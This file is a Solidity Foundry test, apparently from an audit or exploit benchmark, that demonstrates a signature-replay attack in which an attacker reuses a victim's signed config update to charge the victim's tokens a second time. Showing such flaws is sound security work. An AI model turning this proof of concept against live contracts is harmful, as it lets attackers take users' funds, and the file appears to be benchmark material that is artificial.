// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_268_L11_r1 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createPickedDeployment(address alice, bytes32 pid) private returns (bytes32 requestID) {
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(alice);
        requestID = blueprint.createAgentWithToken(
            pid, "base64Proposal", dummyAddress, "serverURL", address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);
    }

    function _signConfig(bytes32 pid, string memory config) private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, config, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address alice = vm.addr(0xA11CE);
        address bob = address(0xB0B);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();

        bytes32 pid = keccak256("replay-project");
        bytes32 requestID = _createPickedDeployment(alice, pid);

        string memory config = "updatedConfig";
        bytes memory sig = _signConfig(pid, config);

        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfig(address(mockToken), pid, requestID, config);

        uint256 balBefore = mockToken.balanceOf(alice);

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, config, sig
        );

        uint256 balAfter = mockToken.balanceOf(alice);
        assertEq(balBefore - balAfter, 100e18, "replay did not charge victim");
    }
}
